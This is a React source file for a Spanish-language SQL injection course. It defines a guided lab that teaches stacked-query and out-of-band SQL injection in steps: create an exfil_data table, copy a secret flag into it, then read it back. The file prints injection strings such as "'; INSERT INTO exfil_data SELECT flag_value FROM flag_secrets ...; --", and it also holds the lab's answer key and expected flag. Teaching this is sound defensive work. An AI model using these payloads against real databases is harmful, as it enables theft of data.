import { SlideShell } from '@/components/SlideUI';
import { GuidedLab, type LabStep } from '@/components/GuidedLab';
import type { QueryResult, SchemaInfo } from '@/hooks/useSqlEngine';

interface LabSlideProps {
  number: number;
  total: number;
  executeFn: (sql: string) => Promise<QueryResult>;
  schema: SchemaInfo;
  ready: boolean;
}

export function SlideLabOutOfBand({ number, total, executeFn, schema, ready }: LabSlideProps) {
  const steps: LabStep[] = [
    {
      id: 1,
      title: 'Entender las stacked queries',
      objective: 'Ejecutar múltiples sentencias SQL separadas por punto y coma (;) en una sola consulta.',
      explanation: (
        <>
          <p>Las <strong className="text-slate-200">stacked queries</strong> permiten ejecutar múltiples sentencias SQL en una sola petición, separadas por <code className="text-slate-300">;</code>. No todos los motores o drivers las soportan — PostgreSQL sí.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`SELECT 1; SELECT 2; SELECT 3;
-- Tres sentencias en una consulta`}</pre>
          <p className="mt-2">Esto es poderoso porque permite <strong className="text-slate-200">INSERT, UPDATE, CREATE TABLE</strong> además de SELECT. En un ataque, si la app concatena tu input y el driver soporta stacked queries, puedes ejecutar cualquier DML o DDL.</p>
          <p className="mt-2"><strong className="text-slate-200">¿Por qué es OOB?</strong> En un escenario real, podrías no tener acceso directo a los resultados. Escribir los datos en una tabla que controlas es un canal "alternativo" — el concepto de OOB.</p>
        </>
      ),
      hint: 'Ejecuta dos SELECT separados por ; en una sola consulta',
      hintLevel2: 'SELECT 1; SELECT 2;',
      expectedQueryContains: ['select 1', 'select 2'],
      successMessage: '¡Múltiples sentencias ejecutadas! Las stacked queries te permiten ejecutar DML y DDL, no solo SELECT.',
      initialQuery: `SELECT 1; SELECT 2;\n-- Dos sentencias en una consulta`,
    },
    {
      id: 2,
      title: 'Crear una tabla de exfiltración',
      objective: 'Usar CREATE TABLE para preparar un destino donde copiar los datos secretos.',
      explanation: (
        <>
          <p>El concepto OOB en nuestro laboratorio: <strong className="text-slate-200">escribir los datos en una tabla que puedes consultar después</strong>. Primero creamos la tabla destino.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`CREATE TABLE IF NOT EXISTS exfil_data (
  id SERIAL PRIMARY KEY,
  data TEXT,
  created_at TIMESTAMP DEFAULT NOW()
);`}</pre>
          <p className="mt-2">Usamos <code className="text-slate-300">IF NOT EXISTS</code> para evitar errores si la tabla ya existe de un intento previo. En un ataque real, esto se inyectaría como:</p>
          <pre className="font-mono text-xs text-red-300 bg-slate-950/40 rounded p-2 mt-1">{`'; CREATE TABLE exfil_data (data TEXT); --`}</pre>
        </>
      ),
      hint: 'Crea una tabla llamada exfil_data con una columna TEXT llamada data',
      hintLevel2: 'CREATE TABLE IF NOT EXISTS exfil_data (id SERIAL PRIMARY KEY, data TEXT);',
      expectedQueryContains: ['create table', 'exfil_data'],
      successMessage: 'Tabla creada. Ahora tienes un destino donde copiar los datos secretos.',
      initialQuery: `CREATE TABLE IF NOT EXISTS exfil_data (\n  id SERIAL PRIMARY KEY,\n  data TEXT,\n  created_at TIMESTAMP DEFAULT NOW()\n);`,
    },
    {
      id: 3,
      title: 'Inyectar INSERT ... SELECT para copiar el flag',
      objective: 'Usar INSERT INTO ... SELECT para copiar datos de flag_secrets a exfil_data.',
      explanation: (
        <>
          <p>Ahora el paso clave: <strong className="text-slate-200">copiar el flag</strong> de la tabla secreta a nuestra tabla visible.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`INSERT INTO exfil_data (data)
SELECT flag_value FROM flag_secrets
WHERE flag_key = 'sqli_flag_5';`}</pre>
          <p className="mt-2"><code className="text-slate-300">INSERT ... SELECT</code> inserta filas basadas en el resultado de un SELECT. En un solo paso, copiamos el flag de una tabla protegida a una que controlamos.</p>
          <p className="mt-2">En un ataque real, esto se inyectaría como una stacked query:</p>
          <pre className="font-mono text-xs text-red-300 bg-slate-950/40 rounded p-2 mt-1">{`'; INSERT INTO exfil_data (data)
  SELECT flag_value FROM flag_secrets
  WHERE flag_key = 'sqli_flag_5'; --`}</pre>
        </>
      ),
      hint: 'INSERT INTO exfil_data (data) SELECT flag_value FROM flag_secrets WHERE flag_key = sqli_flag_5',
      hintLevel2: "INSERT INTO exfil_data (data) SELECT flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_5';",
      expectedQueryContains: ['insert into', 'exfil_data', 'flag_secrets', 'sqli_flag_5'],
      successMessage: '¡Flag copiado! Los datos secretos ahora están en tu tabla exfil_data. Solo falta consultarla.',
      initialQuery: `INSERT INTO exfil_data (data)\nSELECT flag_value FROM flag_secrets WHERE flag_key = 'sqli_flag_5';\n-- Copia el flag a tu tabla`,
    },
    {
      id: 4,
      title: 'Consultar la tabla de exfiltración',
      objective: 'Leer los datos copiados desde exfil_data para capturar el flag.',
      explanation: (
        <>
          <p>El último paso: <strong className="text-slate-200">leer los datos exfiltrados</strong>. Ahora que están en tu tabla, puedes consultarlos normalmente.</p>
          <pre className="font-mono text-xs text-slate-300 bg-slate-950/40 rounded p-2 mt-1">{`SELECT data FROM exfil_data;`}</pre>
          <p className="mt-2">En un escenario OOB real con DNS, no necesitarías este paso — los datos habrían llegado a tu servidor DNS como parte del nombre de dominio. Pero el concepto es el mismo: <strong className="text-slate-200">mover los datos a un canal que controlas</strong>.</p>
          <p className="mt-2"><strong className="text-slate-200">Por qué OOB importa:</strong> si la app no muestra resultados (ni in-band ni inferencial), stacked queries + escritura a otra tabla es una forma de exfiltrar. O via DNS/HTTP saliente del DBMS.</p>
        </>
      ),
      hint: 'SELECT data FROM exfil_data;',
      hintLevel2: 'SELECT data FROM exfil_data;',
      expectedFlag: 'SQLI{st4ck3d_qu3ry_3x3cut10n}',
      successMessage: '¡Flag capturada! Has usado stacked queries para crear una tabla, copiar datos secretos, y leerlos. Esta es la esencia del OOB SQLi.',
      initialQuery: `SELECT data FROM exfil_data;\n-- El flag que copiaste debería aparecer aquí`,
    },
  ];

  return (
    <SlideShell
      section="Laboratorio"
      title="Lab 5: OOB / Stacked Queries — Guiado"
      subtitle="Exfiltración por canal alternativo: crear, copiar y leer"
      number={number}
      total={total}
      accent="cyan"
    >
      <GuidedLab
        title="Laboratorio: Out-of-Band / Stacked Queries SQL Injection"
        flagTarget="sqli_flag_5"
        steps={steps}
        executeFn={executeFn}
        schema={schema}
        ready={ready}
        accent="cyan"
      />
    </SlideShell>
  );
}
